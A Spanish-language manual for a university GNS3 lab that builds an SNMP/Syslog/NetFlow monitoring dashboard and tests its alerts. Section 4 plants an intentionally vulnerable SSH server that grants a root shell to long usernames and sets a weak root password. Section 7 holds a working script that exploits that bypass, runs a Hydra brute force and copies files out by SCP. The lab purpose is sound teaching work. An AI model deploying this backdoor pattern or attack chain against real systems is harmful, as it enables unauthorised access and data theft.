# Manual de implementación y pruebas de monitorización de redes en GNS3

**Proyecto:** Equipo Cochilocos — ESCOM IPN  
**Entorno:** GNS3, GNS3 VM y nodos Linux Alpine  
**Tecnologías:** SNMP, Syslog, NetFlow, SSH, SCP y Python  
**Documento base:** `Texto pegado.txt`

> Este manual reorganiza el texto proporcionado en una secuencia reproducible. Los tres scripts originales se conservan sin
cambios funcionales. Las aclaraciones y comprobaciones adicionales están identificadas como tales. Las pruebas son exclusivamente para una topología de laboratorio propia, aislada y con datos ficticios. No se debe conectar el servidor deliberadamente vulnerable a redes reales.

## Índice

1. [Objetivo y alcance](#1-objetivo-y-alcance)
2. [Topología y requisitos previos](#2-topología-y-requisitos-previos)
3. [Diagnóstico del error de instalación](#3-diagnóstico-del-error-de-instalación)
4. [Configuración de Srv-Secreto](#4-configuración-de-srv-secreto)
5. [Configuración de NMS-Admin](#5-configuración-de-nms-admin)
6. [Puente web en GNS3 VM](#6-puente-web-en-gns3-vm)
7. [Pruebas controladas en PC-Atacante](#7-pruebas-controladas-en-pc-atacante)
8. [Verificación integral y evidencias](#8-verificación-integral-y-evidencias)
9. [Solución de problemas y limitaciones](#9-solución-de-problemas-y-limitaciones)
10. [Lista de comprobación y cierre](#10-lista-de-comprobación-y-cierre)

## 1. Objetivo y alcance

Implementar un escenario de administración y monitorización de redes en GNS3 que permita observar el estado de un router, sus eventos y los flujos de tráfico que atraviesan la red. El escenario utiliza un servidor de pruebas con archivos ficticios, una estación de monitorización y un cliente que genera tráfico de prueba para evaluar las alertas del panel.

El panel integra tres fuentes de información:

- **SNMP:** consulta del nombre y tiempo de actividad del router R1-Cochilocos.
- **Syslog:** recepción y visualización de los últimos eventos enviados al servidor de monitorización.
- **NetFlow:** recopilación y análisis de registros de flujos, con barras de volumen de bytes y reglas de alerta por volumen o cantidad de paquetes.

## 2. Topología y requisitos previos

### 2.1. Nodos y direccionamiento

| Nodo | Dirección IPv4 | Puerta de enlace | Función |
|---|---|---|---|
| R1-Cochilocos | 192.168.10.1 / 200.10.10.1 | No indicada | Enrutamiento y exportación de telemetría |
| Srv-Secreto | 192.168.10.30/24 | 192.168.10.1 | Servidor de archivos ficticios y servicios SSH de laboratorio |
| NMS-Admin | 192.168.10.10/24 | 192.168.10.1 | Receptor de Syslog y NetFlow, cliente SNMP y panel web |
| PC-Atacante | 200.10.10.2/24 | 200.10.10.1 | Cliente de pruebas controladas |
| GNS3 VM | 192.168.56.102 | No indicada | Puente web hacia el panel |
| NAT1 | No indicada | No aplica | Acceso temporal a Internet para instalar paquetes |

Representación lógica inferida a partir del texto (no es un esquema físico verificado):

```text
                          NAT1 (temporal)
                                 |
                       FastEthernet1/1
                                 |
PC-Atacante ------------ R1-Cochilocos ----------- Red 192.168.10.0/24
200.10.10.2/24           200.10.10.1 / 192.168.10.1        |
                                                  +-------+-------+
                                                  |               |
                                              Srv-Secreto      NMS-Admin
                                              .30              .10
                                                                  |
                                                         Puente web lógico
                                                                  |
                                                    GNS3 VM 192.168.56.102
                                                                  |
                                                           Navegador :8080
```

### 2.2. Puertos y protocolos

| Servicio | Puerto | Transporte | Uso |
|---|---:|---|---|
| SNMP | 161 | UDP | Consulta al router |
| Syslog | 514 | UDP | Recepción en NMS-Admin |
| NetFlow | 9995 | UDP | Recepción en NMS-Admin |
| SSH convencional | 22 | TCP | Servicio de laboratorio de Srv-Secreto |
| SSH vulnerable simulado | 2222 | TCP | Demostración de autenticación defectuosa |
| HTTP | 8080 | TCP | Panel web y acceso mediante puente |

### 2.3. Preparación

1. Abrir el proyecto en GNS3 e iniciar los nodos necesarios.
2. Comprobar que NAT1 esté conectado a la interfaz `FastEthernet1/1` de R1-Cochilocos antes de ejecutar los dos scripts de instalación.
3. Confirmar que el router tiene configuradas las rutas, la salida NAT temporal y la conectividad entre las dos subredes.
4. Confirmar que el router permite consultas SNMPv2c con la comunidad de laboratorio `cochilocosRO`, envía Syslog a `192.168.10.10:514` y exporta NetFlow a `192.168.10.10:9995`.
5. Abrir las consolas de Srv-Secreto y NMS-Admin con permisos de administración.
6. Verificar que PC-Atacante ya cuenta con Python 3, cliente SSH/SCP y Hydra. El texto no proporciona su instalación.
7. Disponer de acceso SSH a `gns3@192.168.56.102` y del puente `/tmp/bridge.py` o de su instalador `/tmp/setup_bridge.sh`.

**Alcance del material:** no se incluye la configuración IOS del router, la versión exacta de Alpine, ni el código del puente web. Se consideran prerrequisitos, no componentes instalados por estos scripts.

## 3. Diagnóstico del error de instalación

El texto atribuye el error original a una consulta DNS transitoria al iniciar la conectividad NAT. La secuencia anterior era:

```sh
apk update && apk add ...
```

Si `apk update` devuelve un estado distinto de cero, el operador `&&` impide ejecutar la segunda instrucción. Por ello pudieron quedar sin instalar OpenSSH, Python 3, rsyslog y nfdump.

La estrategia de los scripts nuevos es:

1. Establecer la dirección IP y la ruta predeterminada si no aparecen configuradas.
2. Escribir los servidores DNS `8.8.8.8` y `1.1.1.1`.
3. Enviar dos solicitudes ICMP a `8.8.8.8` para activar la conectividad.
4. Configurar los repositorios Alpine `edge/main` y `edge/community`.
5. Ejecutar `apk add --no-cache` con un máximo de cinco intentos y una pausa de dos segundos tras cada fallo.

**Aclaración:** los reintentos reducen fallos transitorios, pero no garantizan la instalación. Los scripts originales continúan incluso si se agotan los cinco intentos. Se debe verificar que los paquetes estén disponibles antes de seguir.

## 4. Configuración de Srv-Secreto

### 4.1. Crear y ejecutar el script

En la consola de **Srv-Secreto**, copiar el siguiente bloque completo. El heredoc crea `/root/setup_srv.sh` y la última línea lo ejecuta.

```sh
cat << 'EOF' > /root/setup_srv.sh
#!/bin/sh
ip addr show eth0 | grep 192.168.10.30 || ip addr add 192.168.10.30/24 dev eth0
ip route | grep default || ip route add default via 192.168.10.1
printf "nameserver 8.8.8.8\nnameserver 1.1.1.1\n" > /etc/resolv.conf
ping -c 2 8.8.8.8 >/dev/null 2>&1

printf "http://dl-cdn.alpinelinux.org/alpine/edge/main\nhttp://dl-cdn.alpinelinux.org/alpine/edge/community\n" > /etc/apk/repositories
for i in 1 2 3 4 5; do
    apk add --no-cache openssh py3-paramiko && break
    echo "Reintentando descarga ($i/5)..."
    sleep 2
done

cat << 'INNER' > /tmp/cabecera.txt
ID | CLIENTE | CORREO | CREDENCIAL_ACCESO
101 | Juan Perez | jperez@cochilocos.local | Verano2026!
102 | Maria Lopez | mlopez@cochilocos.local | Admin1234
103 | Carlos Ruiz | cruiz@cochilocos.local | Cochilocos#99
104 | Ana Torres | atorres@cochilocos.local | P@ssw0rd2026
--- BLOQUE DE REGISTROS CIFRADOS ---
INNER
dd if=/dev/urandom of=/tmp/relleno.bin bs=1M count=5
cat /tmp/cabecera.txt /tmp/relleno.bin > /root/base_datos_clientes.db
rm -f /tmp/cabecera.txt /tmp/relleno.bin

cat << 'INNER' > "/root/Tesis-maestria final final este si el bueno corregudo v3 el bueno.txt"
TITULO: Implementacion de Arquitecturas de Monitoreo y Deteccion de Intrusiones
AUTOR: Equipo Cochilocos - ESCOM IPN
ESTADO: Version definitiva aprobada (Noviembre 2026)
RESUMEN: Documento confidencial de investigacion almacenado en Srv-Secreto.
INNER

cat << 'INNER' > /root/ssh_vuln.py
import socket, threading, subprocess, os, pty, fcntl, termios, paramiko

host_key = paramiko.RSAKey.generate(2048)

class VulnSSH(paramiko.ServerInterface):
    def check_channel_request(self, kind, chanid):
        return paramiko.OPEN_SUCCEEDED if kind == "session" else paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED
    def check_auth_password(self, username, password):
        return paramiko.AUTH_SUCCESSFUL if len(username) > 100 else paramiko.AUTH_FAILED
    def check_channel_pty_request(self, channel, term, width, height, pixelwidth, pixelheight, modes):
        return True
    def check_channel_shell_request(self, channel):
        return True

def set_ctty():
    os.setsid()
    fcntl.ioctl(0, termios.TIOCSCTTY, 0)

def handle(client):
    try:
        t = paramiko.Transport(client)
        t.add_server_key(host_key)
        t.start_server(server=VulnSSH())
        chan = t.accept(20)
        if not chan:
            return
        chan.send(b"\r\n[!] VULNERABILIDAD SSH EXPLOTADA: Acceso root concedido sin contrasena!\r\n")
        master, slave = pty.openpty()
        subprocess.Popen(["/bin/sh", "-i"], stdin=slave, stdout=slave, stderr=slave, preexec_fn=set_ctty, close_fds=True)
        os.close(slave)
        def to_ssh():
            try:
                while True:
                    d = os.read(master, 1024)
                    if not d: break
                    chan.send(d)
            except Exception:
                pass
            try: chan.close()
            except Exception: pass
        threading.Thread(target=to_ssh, daemon=True).start()
        while True:
            d = chan.recv(1024)
            if not d: break
            os.write(master, d)
    except Exception:
        pass
    finally:
        try: client.close()
        except Exception: pass

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(("0.0.0.0", 2222))
sock.listen(5)
while True:
    c, _ = sock.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
INNER

ssh-keygen -A
echo "root:secreto123" | chpasswd
sed -i 's/^#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
grep -q "^PermitRootLogin yes" /etc/ssh/sshd_config || echo "PermitRootLogin yes" >> /etc/ssh/sshd_config
kill -9 $(pidof sshd) 2>/dev/null
pkill -9 -f ssh_vuln.py 2>/dev/null
/usr/sbin/sshd
python3 /root/ssh_vuln.py </dev/null >/tmp/vuln.log 2>&1 &
sleep 2
echo "=== PUERTOS ACTIVOS EN SRV-SECRETO ==="
netstat -tuln | grep 22
EOF
sh /root/setup_srv.sh
```

### 4.2. Explicación del script

| Etapa | Operación | Resultado previsto |
|---|---|---|
| Red | Configura `eth0`, gateway y DNS | Conectividad de la máquina |
| Dependencias | Instala `openssh` y `py3-paramiko` | Servicios SSH y biblioteca Python |
| Datos de prueba | Escribe cuatro registros y agrega 5 MiB de bytes aleatorios | `/root/base_datos_clientes.db` |
| Documento ficticio | Genera un texto de tesis | Archivo de texto en `/root` |
| Servicio simulado | Crea `/root/ssh_vuln.py` | Servicio SSH intencionalmente defectuoso, separado del convencional |
| SSH convencional | Genera claves, ajusta autenticación y reinicia el servicio | Puerto TCP 22 |
| Inicio y revisión | Ejecuta el servicio simulado y consulta sockets | Puerto TCP 2222 y diagnóstico en `/tmp/vuln.log` |

El archivo `.db` no es una base de datos real ni el relleno aleatorio constituye un cifrado de registros: se usa para generar un volumen de tráfico reproducible. El texto de tesis también es un artefacto ficticio.

### 4.3. Verificación

Ejecutar en Srv-Secreto:

```sh
ip addr show eth0
ip route
apk info -e openssh py3-paramiko
netstat -tuln | grep 22
ls -lh /root/base_datos_clientes.db
cat /tmp/vuln.log
```

Resultado esperado en la lista de sockets (representación abreviada):

```text
0.0.0.0:22     LISTEN
0.0.0.0:2222   LISTEN
```

Si falta un puerto, revisar los paquetes y los mensajes de error antes de continuar. Mantener el nodo aislado de redes ajenas al laboratorio.

## 5. Configuración de NMS-Admin

### 5.1. Crear y ejecutar el script

Con NAT1 todavía conectado, abrir la consola de **NMS-Admin** y pegar el bloque completo:

```sh
cat << 'EOF' > /root/setup_nms.sh
#!/bin/sh
ip addr show eth0 | grep 192.168.10.10 || ip addr add 192.168.10.10/24 dev eth0
ip route | grep default || ip route add default via 192.168.10.1
printf "nameserver 8.8.8.8\nnameserver 1.1.1.1\n" > /etc/resolv.conf
ping -c 2 8.8.8.8 >/dev/null 2>&1

printf "http://dl-cdn.alpinelinux.org/alpine/edge/main\nhttp://dl-cdn.alpinelinux.org/alpine/edge/community\n" > /etc/apk/repositories
for i in 1 2 3 4 5; do
    apk add --no-cache net-snmp-tools rsyslog nfdump python3 && break
    echo "Reintentando descarga ($i/5)..."
    sleep 2
done

cat << 'INNER' > /root/dashboard.py
import http.server, subprocess, html

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        snmp = subprocess.getoutput("snmpget -v2c -c cochilocosRO 192.168.10.1 1.3.6.1.2.1.1.5.0 1.3.6.1.2.1.1.3.0")
        logs = subprocess.getoutput("tail -n 8 /var/log/red.log 2>/dev/null || echo 'Sin eventos Syslog'")
        nf = subprocess.getoutput("nfdump -R /var/log/netflow -o 'fmt:%sa -> %da:%dp (%pr) | Bytes: %byt | Paquetes: %pkt' -s record/bytes 2>/dev/null | head -n 10")
        bars = ""
        for line in nf.splitlines():
            if "Bytes:" in line and "Paquetes:" in line:
                b_val = line.split("Bytes:")[1].split("|")[0].strip()
                p_val = line.split("Paquetes:")[1].strip()
                try:
                    num = float(b_val.replace("M", "").replace("K", "").strip())
                    if "M" in b_val: num *= 1000000
                    elif "K" in b_val: num *= 1000
                except Exception:
                    num = 1000
                try:
                    pkts = int(float(p_val.replace("M", "").replace("K", "").strip()))
                except Exception:
                    pkts = 1
                w = min(100, max(6, int((num / 10900000) * 100)))
                if num > 1000000:
                    col = "#ef4444"
                    tag = " <span style='background:#ef4444;color:#fff;padding:2px 8px;border-radius:4px;font-size:12px'>ALERTA CRITICA: EXFILTRACION &gt; 1 MB</span>"
                elif pkts > 500:
                    col = "#f59e0b"
                    tag = " <span style='background:#f59e0b;color:#000;padding:2px 8px;border-radius:4px;font-size:12px'>ALERTA: RAFAGA DE PAQUETES (FUERZA BRUTA)</span>"
                else:
                    col = "#38bdf8"
                    tag = ""
                bars += f"<div style='margin:12px 0'><b>{html.escape(line)}</b>{tag}<div style='background:{col};height:22px;width:{w}%;border-radius:4px;margin-top:4px'></div></div>"
        page = f"""<html><head><meta http-equiv='refresh' content='10'><title>NMS-Admin</title></head>
        <body style='font-family:sans-serif;background:#0f172a;color:#f1f5f9;padding:24px'>
        <h1>Panel Grafico de Monitorizacion (SNMP + Syslog + NetFlow)</h1>
        <div style='background:#1e293b;padding:16px;border-radius:8px;margin-bottom:16px'>
        <h2>1. Telemetria SNMP (R1-Cochilocos)</h2><pre>{html.escape(snmp)}</pre></div>
        <div style='background:#1e293b;padding:16px;border-radius:8px;margin-bottom:16px'>
        <h2>2. Grafica NetFlow por Volumen de Bytes</h2>{bars or '<p>Esperando flujos de red...</p>'}</div>
        <div style='background:#1e293b;padding:16px;border-radius:8px'>
        <h2>3. Eventos Syslog (UDP 514)</h2><pre>{html.escape(logs)}</pre></div>
        </body></html>"""
        self.send_response(200)
        self.send_header("Content-type", "text/html")
        self.end_headers()
        self.wfile.write(page.encode())

http.server.HTTPServer(('0.0.0.0', 8080), Handler).serve_forever()
INNER

printf 'module(load="imudp")\ninput(type="imudp" port="514")\n*.* /var/log/red.log\n' > /etc/rsyslog.conf
kill -9 $(pidof rsyslogd) 2>/dev/null; rm -f /var/run/rsyslogd.pid
rsyslogd
mkdir -p /var/log/netflow
kill -9 $(pidof nfcapd) 2>/dev/null
nfcapd -D -w /var/log/netflow -p 9995
pkill -9 -f dashboard.py 2>/dev/null
python3 /root/dashboard.py </dev/null >/tmp/dash.log 2>&1 &
sleep 2
echo "=== DASHBOARD ACTIVO EN NMS-ADMIN ==="
netstat -tuln | grep 8080
EOF
sh /root/setup_nms.sh
```

### 5.2. Funcionamiento del panel

El programa `/root/dashboard.py` utiliza `http.server` para escuchar en el puerto 8080 y generar HTML en cada petición. La página se refresca cada diez segundos.

| Componente | Consulta o ruta | Información |
|---|---|---|
| SNMP | OID `1.3.6.1.2.1.1.5.0` | `sysName`: nombre del router |
| SNMP | OID `1.3.6.1.2.1.1.3.0` | `sysUpTime`: tiempo desde la inicialización de la parte de gestión |
| Syslog | `/var/log/red.log` | Últimas ocho líneas del registro |
| NetFlow | `/var/log/netflow` | Registros de flujo ordenados por bytes |
| HTTP | `0.0.0.0:8080` | Publicación del panel |

El receptor `rsyslogd` escucha UDP 514 y escribe los eventos en `/var/log/red.log`. `nfcapd` recibe flujos por UDP 9995 y los almacena en `/var/log/netflow`. `nfdump` consulta esos archivos; el programa obtiene hasta diez líneas de salida y dibuja las que contienen los campos de bytes y paquetes.

### 5.3. Reglas de visualización

| Prioridad | Condición del código | Color | Significado mostrado |
|---:|---|---|---|
| 1 | Bytes > 1 000 000 | Rojo | Alerta crítica de posible exfiltración |
| 2 | Paquetes > 500, si no se cumple la anterior | Ámbar | Ráfaga de paquetes, posible fuerza bruta |
| 3 | No se cumple ninguna anterior | Azul | Tráfico sin alerta según estos umbrales |

La anchura se calcula con `min(100, max(6, int((num / 10900000) * 100)))`, de modo que queda entre 6 % y 100 %. Los umbrales son heurísticos por registro de flujo, no pruebas concluyentes de un ataque. El código original aplica primero la regla roja.

### 5.4. Verificación

En NMS-Admin ejecutar:

```sh
ip addr show eth0
ip route
netstat -tuln | grep -E '8080|514|9995'
snmpget -v2c -c cochilocosRO 192.168.10.1 1.3.6.1.2.1.1.5.0 1.3.6.1.2.1.1.3.0
ls -lh /var/log/netflow
cat /tmp/dash.log
```

Debe existir un socket TCP en el puerto 8080 en estado `LISTEN` y receptores UDP en 514 y 9995. Los sockets UDP no tienen por qué mostrar `LISTEN`. La consulta SNMP debe devolver el nombre y tiempo de actividad. Los registros NetFlow y Syslog dependen de que el router esté exportando información.

## 6. Puente web en GNS3 VM

### 6.1. Retirar el NAT temporal

Una vez instaladas y verificadas las dependencias de Srv-Secreto y NMS-Admin:

1. Regresar al lienzo de GNS3.
2. Seleccionar NAT1 con clic derecho.
3. Elegir **Delete** para retirarlo, tal como indica el texto.
4. Mantener la comunicación interna entre las redes de laboratorio.

### 6.2. Acceder a la VM y arrancar el puente

Desde un terminal con acceso a la GNS3 VM:

```sh
ssh gns3@192.168.56.102
```

En la sesión SSH de la VM ejecutar los comandos originales:

```sh
pkill -f /tmp/bridge.py 2>/dev/null
python3 /tmp/bridge.py &
```

Si `/tmp/bridge.py` no existe, el texto indica ejecutar:

```sh
bash /tmp/setup_bridge.sh
```

El instalador no se adjuntó. Si ambos archivos faltan, esta etapa no se puede reproducir únicamente con el material entregado.

### 6.3. Abrir y verificar el panel

En el navegador del equipo anfitrión, acceder a:

[http://192.168.56.102:8080](http://192.168.56.102:8080)

La VM debería imprimir un mensaje similar a:

```text
Puente listo en http://192.168.56.102:8080 (PID=...)
```

Comprobar que aparecen las tres secciones: telemetría SNMP, gráfica NetFlow y eventos Syslog. La disponibilidad de cada sección depende de las fuentes de datos.

## 7. Pruebas controladas en PC-Atacante

### 7.1. Preparación y ejecución

Solo después de verificar el aislamiento del laboratorio y que el panel carga, abrir la consola de **PC-Atacante**. El siguiente es el script original de la demostración, diseñado para los servicios y datos ficticios creados en la sección 4. No utilizar contra equipos externos ni credenciales reales.

```sh
cat << 'EOF' > /root/ataque_completo.sh
#!/bin/sh
ip addr show eth0 | grep 200.10.10.2 || ip addr add 200.10.10.2/24 dev eth0
ip route | grep default || ip route add default via 200.10.10.1
rm -f /root/.ssh/known_hosts
printf "123456\nadmin\npassword\nroot123\nsecreto123\n" > /tmp/diccionario.txt

cat << 'INNER' > /tmp/auto_attack.py
import pty, os, subprocess, time

def interact(cmd, password, cmds_after=None):
    master, slave = pty.openpty()
    p = subprocess.Popen(cmd, stdin=slave, stdout=slave, stderr=slave, close_fds=True)
    os.close(slave)
    buf = b""
    sent_pass = False
    sent_cmds = False
    while True:
        try:
            data = os.read(master, 1024)
            if not data:
                break
            os.write(1, data)
            buf += data
            if not sent_pass and b"password:" in buf.lower():
                time.sleep(0.3)
                os.write(master, (password + "\n").encode())
                sent_pass = True
                buf = b""
            elif cmds_after and sent_pass and not sent_cmds and b"#" in buf:
                time.sleep(0.3)
                for c in cmds_after:
                    os.write(master, (c + "\n").encode())
                    time.sleep(0.4)
                sent_cmds = True
        except OSError:
            break
    os.close(master)
    p.wait()

print("\n=== [1/3] ATAQUE 1: BYPASS SSH PUERTO 2222 ===")
interact(
    ["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-p", "2222", f"{'A'*120}@192.168.10.30"],
    "",
    ["whoami && hostname", "ls -lh /root", "exit"]
)

print("\n=== [2/3] ATAQUE 2: FUERZA BRUTA HYDRA PUERTO 22 ===")
subprocess.run(["hydra", "-l", "root", "-P", "/tmp/diccionario.txt", "-t", "4", "192.168.10.30", "ssh"])

print("\n=== [3/3] EXFILTRACION DE ARCHIVOS POR SCP ===")
interact(
    ["scp", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "root@192.168.10.30:/root/base_datos_clientes.db", "/tmp/"],
    "secreto123"
)
interact(
    ["scp", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "root@192.168.10.30:/root/Tesis-maestria final final este si el bueno corregudo v3 el bueno.txt", "/tmp/"],
    "secreto123"
)
INNER

python3 /tmp/auto_attack.py

echo ""
echo "=== EVIDENCIA DE ARCHIVOS ROBADOS EN PC-ATACANTE ==="
ls -lh /tmp/
head -n 6 /tmp/base_datos_clientes.db
cat "/tmp/Tesis-maestria final final este si el bueno corregudo v3 el bueno.txt"
EOF
sh /root/ataque_completo.sh
```

### 7.2. Secuencia de la demostración original

1. El script configura la dirección de PC-Atacante y su puerta de enlace.
2. Prepara un diccionario de credenciales ficticias y un programa de automatización de terminal.
3. La primera etapa prueba el fallo de autenticación introducido deliberadamente en el servicio SSH de laboratorio del puerto 2222.
4. La segunda etapa genera intentos de autenticación sobre el servicio SSH convencional del puerto 22.
5. La tercera etapa transfiere los dos archivos ficticios mediante SCP para generar flujos de mayor volumen.
6. Al final se muestran los archivos obtenidos y una parte de su contenido como evidencia local.

### 7.3. Resultados previstos

- Identificación del usuario y nombre del servidor de laboratorio en la primera prueba.
- Resultado de la prueba de autenticación en la segunda etapa.
- Presencia de la base de datos ficticia y el documento de tesis en `/tmp/` de PC-Atacante.
- Generación de tráfico observable en los registros NetFlow.
- Aparición de alertas ámbar y roja **si** los flujos capturados superan los umbrales configurados.

El texto propone esperar 20 segundos antes de revisar el panel. Esta espera no garantiza que los registros ya se hayan exportado y cerrado; puede ser necesario aguardar el ciclo configurado de exportación y rotación.

## 8. Verificación integral y evidencias

| Evidencia | Dónde obtenerla | Resultado esperado |
|---|---|---|
| Topología | Lienzo GNS3 | Nodos conectados y NAT temporal retirado al finalizar instalaciones |
| Puertos SSH | Srv-Secreto | TCP 22 y 2222 activos |
| Servicios de monitorización | NMS-Admin | TCP 8080, UDP 514 y UDP 9995 |
| Telemetría SNMP | NMS-Admin / navegador | Nombre y tiempo de actividad del router |
| Eventos Syslog | `/var/log/red.log` | Mensajes recibidos del router |
| Registros NetFlow | `/var/log/netflow` | Archivos de flujos y registros consultables |
| Panel web | Navegador del anfitrión | Tres secciones visibles |
| Prueba de tráfico | PC-Atacante | Salida de las tres etapas de laboratorio |
| Alertas | Panel web | Barras según los umbrales efectivamente superados |

Para documentar la práctica, guardar capturas de la topología, de las verificaciones de puertos, del panel antes y después de las pruebas, y de los registros asociados. Registrar fecha, origen, destino, bytes, paquetes y resultado. No presentar resultados esperados como si fueran capturas reales.

## 9. Solución de problemas y limitaciones

Las comprobaciones de esta sección son observaciones adicionales al texto original; los scripts no se han ejecutado en GNS3 para validarlas.

| Síntoma | Posible causa | Comprobación o acción |
|---|---|---|
| `DNS: transient error` | NAT sin conectividad inicial o DNS no disponible | Revisar conexión de NAT1, rutas y resolución DNS |
| Paquetes no instalados | Los cinco reintentos fallaron o los repositorios no son compatibles | Revisar salida de `apk`, versión Alpine y paquetes instalados |
| IP o ruta incorrecta | Los comandos solo comprueban si existe alguna coincidencia | Revisar `ip addr show eth0` e `ip route` |
| No aparece 2222 | Dependencia o proceso Python fallido | Consultar `/tmp/vuln.log` |
| No aparece 8080 | Dashboard detenido o puerto ocupado | Consultar `/tmp/dash.log` y sockets |
| SNMP sin respuesta | Comunidad, ruta, ACL o agente SNMP no configurados | Comprobar consulta desde NMS-Admin y configuración del router |
| Syslog vacío | Router no exporta o UDP 514 no llega | Revisar receptor y destino de exportación |
| NetFlow sin datos | Exportación deshabilitada, intervalo de rotación o sintaxis incompatible con la versión | Revisar `nfcapd -h`, archivos y configuración del exportador |
| Puente no disponible | Faltan scripts previos o la VM no puede alcanzar el NMS | Verificar archivos y conectividad; el código del puente no forma parte de la fuente |
| No aparece barra ámbar | No se supera el umbral por flujo, o la regla roja prevalece | Comparar bytes y paquetes de los registros capturados |
| No aparece barra roja | El archivo se distribuye en varios registros por debajo del umbral o no se ha exportado | Revisar registros y tiempos de exportación |

Otras limitaciones técnicas de la implementación:

- Los repositorios `edge` y el uso de HTTP se conservan del original; su compatibilidad y disponibilidad no están verificadas. No conviene sustituir repositorios de una instalación estable sin revisar la versión.
- Los scripts sobrescriben archivos de configuración, reinician procesos de forma abrupta y eliminan el archivo de hosts conocidos del cliente. Deben usarse únicamente en nodos desechables del laboratorio.
- El cálculo de paquetes elimina sufijos `K` y `M` sin aplicar su multiplicador, a diferencia del cálculo de bytes. Puede subestimar cantidades abreviadas.
- El automatizador de terminal no tiene un tiempo límite general; puede quedar esperando si no aparece la solicitud de contraseña o el prompt esperado. Los códigos de salida de las pruebas no se verifican de forma exhaustiva.
- La regla de volumen no distingue transferencias legítimas de una exfiltración real, y una ráfaga de paquetes no demuestra por sí sola fuerza bruta. El panel es una demostración de monitorización basada en umbrales, no un IDS validado.

## 10. Lista de comprobación y cierre

- [ ] NAT1 conectado temporalmente a FastEthernet1/1.
- [ ] Router y rutas internas operativos.
- [ ] Dependencias de Srv-Secreto instaladas y puertos verificados.
- [ ] Archivos ficticios creados.
- [ ] Dependencias de NMS-Admin instaladas.
- [ ] Receptores Syslog y NetFlow operativos.
- [ ] Consulta SNMP correcta.
- [ ] NAT1 retirado antes de las pruebas controladas.
- [ ] Puente web disponible y panel visible en el navegador.
- [ ] Pruebas ejecutadas solo sobre nodos del laboratorio.
- [ ] Registros y alertas revisados y documentados.
- [ ] Servicios intencionalmente vulnerables detenidos y laboratorio apagado o restaurado a su estado seguro.

### Estado de validación

Este documento es una reorganización detallada del material aportado, no un informe de ejecución. Los resultados se presentan como esperados. No se dispone de la configuración completa del router, el código del puente ni capturas reales de la ejecución. Por ello no se certifica que la instalación, las transferencias o las alertas se produzcan en una topología concreta.
